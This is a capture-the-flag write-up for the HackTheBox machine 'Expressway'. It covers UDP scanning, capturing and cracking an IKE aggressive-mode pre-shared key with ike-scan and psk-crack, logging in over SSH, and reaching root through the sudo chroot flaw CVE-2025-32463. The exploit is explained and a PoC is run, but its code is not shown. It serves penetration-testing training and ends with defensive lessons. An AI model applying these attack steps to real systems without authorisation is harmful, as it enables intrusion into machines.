---
title: "Expressway"
date: 2026-03-07
tags: [linux, ike, vpn, psk-crack, ssh, CVE-2025-32463, sudo, privesc]
difficulty: easy
platform: HTB
description: "Linux box with IKE/ISAKMP on UDP/500: crack the PSK with psk-crack, SSH in, then exploit a vulnerable sudo version (CVE-2025-32463) to root."
summary: "An IKE pre-shared key cracks into SSH, then a vulnerable sudo gives root"
featured: false
scene: road
chain: ["IKE on UDP/500", "PSK crack", "SSH", "sudo CVE-2025-32463", "root"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | Expressway |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Status** | Retired |

> Walkthrough is sanitised, no flags or live secrets included.

## TL;DR

- UDP/500 open → IKE aggressive mode handshake → PSK hash captured
- `psk-crack` with rockyou.txt → plaintext PSK recovered
- SSH as `ike` user (identity from IKE response) → `user.txt`
- `sudo --version` → 1.9.17 → CVE-2025-32463 → root shell

## Tools Used

- nmap, ike-scan, psk-crack, ssh

## Setup / Notes

```
VM: Parrot
Run both TCP and UDP nmap scans. The key service is on UDP.
```

---

## Recon

```bash
nmap -sC -sV 10.129.211.69       # TCP
nmap -sU --top-ports 100 10.129.211.69  # UDP
```

```
22/tcp  open  ssh     OpenSSH 10.0p2 Debian 8
500/udp open  isakmp
```

Only two services: SSH and ISAKMP (IKE VPN). No web ports, no HTTP. The attack surface is the IKE service.

> **Why UDP matters**: IKE lives on UDP/500. A TCP-only scan would miss this entirely. Always run UDP scans.

---

## Enumeration

### IKE Aggressive Mode

IKE has two modes: Main Mode (identity protected) and Aggressive Mode (identity sent in cleartext + handshake hash exposed). Probe with ike-scan:

```bash
sudo ike-scan -A 10.129.211.69
```

```
Starting ike-scan 1.9.5 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
10.129.211.69 Aggressive Mode Handshake returned HDR=(CKY-R=a9ba19488d0dd2f6)
  SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800)
  KeyExchange(128 bytes) Nonce(32 bytes)
  ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
  VID=09002689dfd6b712 (XAUTH)
  VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0)
  Hash(20 bytes)

Ending ike-scan 1.9.5: 1 hosts scanned in 0.017 seconds (60.36 hosts/sec).
1 returned handshake; 0 returned notify
```

We observe the peer identity: `ike@expressway.htb`. The server returned a handshake, so add `-P` to print the parameters we need to crack the PSK:

```bash
sudo ike-scan -A -P 10.129.211.69
```

```
Starting ike-scan 1.9.5 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
10.129.211.69 Aggressive Mode Handshake returned HDR=(CKY-R=99a2e5a5558973ca)
  SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800)
  KeyExchange(128 bytes) Nonce(32 bytes)
  ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
  VID=09002689dfd6b712 (XAUTH)
  VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0)
  Hash(20 bytes)

IKE PSK parameters (g_xr:g_xi:cky_r:cky_i:sai_b:idir_b:ni_b:nr_b:hash_r):
<IKE_PSK_HASH_REDACTED>

Ending ike-scan 1.9.5: 1 hosts scanned in 0.017 seconds (60.52 hosts/sec).
1 returned handshake; 0 returned notify
```

We successfully captured the IKE PSK handshake hash ready for cracking. Save the hash and crack it. I use **psk-crack** because it ships with ike-scan and reads this output directly. Hashcat can crack it too: mode 5400 for IKE-PSK SHA1, which is what we have here, or 5300 for MD5.

### Crack the PSK

```bash
psk-crack -d /usr/share/wordlists/rockyou.txt hash.txt
```

```
key "<PASSWORD>" matches SHA1 hash <HASH>
Completed: 8045040 iterations in 4.9 seconds
```

PSK recovered. This becomes the SSH password for the `ike` user.

---

## Exploit

```bash
ssh ike@10.129.211.69
```

Logged in. Grab user flag:

![user.txt as ike](/images/writeups/expressway/user.png)

---

## Privilege Escalation: CVE-2025-32463

Check sudo:

```bash
sudo --version
```

```
Sudo version 1.9.17
```

Sudo reports version 1.9.17. Search for public advisories affecting this version, **CVE-2025-32463** is a local privilege escalation vulnerability in sudo 1.9.14 up to and including 1.9.17, with a public PoC available.

The bug is in `sudo -R` (`--chroot`), which runs a command inside another root directory. Vulnerable versions switch to that directory while they're still checking whether you're allowed to run the command. During that check, sudo reads `/etc/nsswitch.conf`, the file that tells Linux which libraries to use for looking up users. Because sudo has already switched, it reads the copy in our directory instead of the real one.

So we make a directory we control, put our own `nsswitch.conf` in it and point it to a malicious library. Sudo loads that library as root, before it has decided whether we're allowed to do anything. That's why this works without any sudo rights. The PoC automates these steps:

```bash
nano exploit.sh   # paste the PoC
chmod +x exploit.sh
./exploit.sh
```

Root shell spawned:

![root shell via CVE-2025-32463](/images/writeups/expressway/root.png)

---

## Lessons Learned

- Never skip UDP scans: IKE, SNMP, TFTP, and DNS all live on UDP
- IKE aggressive mode leaks the peer identity and a crackable PSK hash, use Main Mode in production
- Always check `sudo --version` during local enum, even minor version differences can expose known CVEs
- `psk-crack` is the quickest route for an IKE PSK hash, and hashcat modes 5300 and 5400 handle the same format

## References

- [CVE-2025-32463 PoC](https://github.com/K1tt3h/CVE-2025-32463-POC)
- [Sudo advisory for CVE-2025-32463](https://www.sudo.ws/security/advisories/chroot_bug/)
- [ike-scan](https://github.com/royhills/ike-scan)
